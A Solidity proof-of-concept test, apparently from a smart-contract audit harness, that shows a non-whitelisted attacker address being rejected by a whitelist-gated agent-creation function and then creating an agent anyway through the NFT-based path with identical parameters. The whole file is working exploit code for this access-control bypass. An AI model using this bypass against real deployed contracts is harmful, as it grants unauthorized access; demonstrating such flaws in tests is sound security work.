// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        uint256 tokenId = 1;
        nft.mint(attacker, tokenId);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory serverURL = "https://example.com";
        address worker = address(0);

        // Whitelist-gated path must reject the non-whitelisted attacker.
        vm.prank(attacker);
        vm.expectRevert("User is not in whitelist");
        blueprint.createAgentWithWhitelistUsers(pid, proposal, worker, serverURL, tokenId);

        // Bypass via the NFT path with identical parameters.
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            pid, proposal, worker, serverURL, tokenId
        );
        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Forbidden effect: agent created for the non-whitelisted attacker.
        bytes32 reqId = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(reqId != bytes32(0), "agent not created");
    }
}
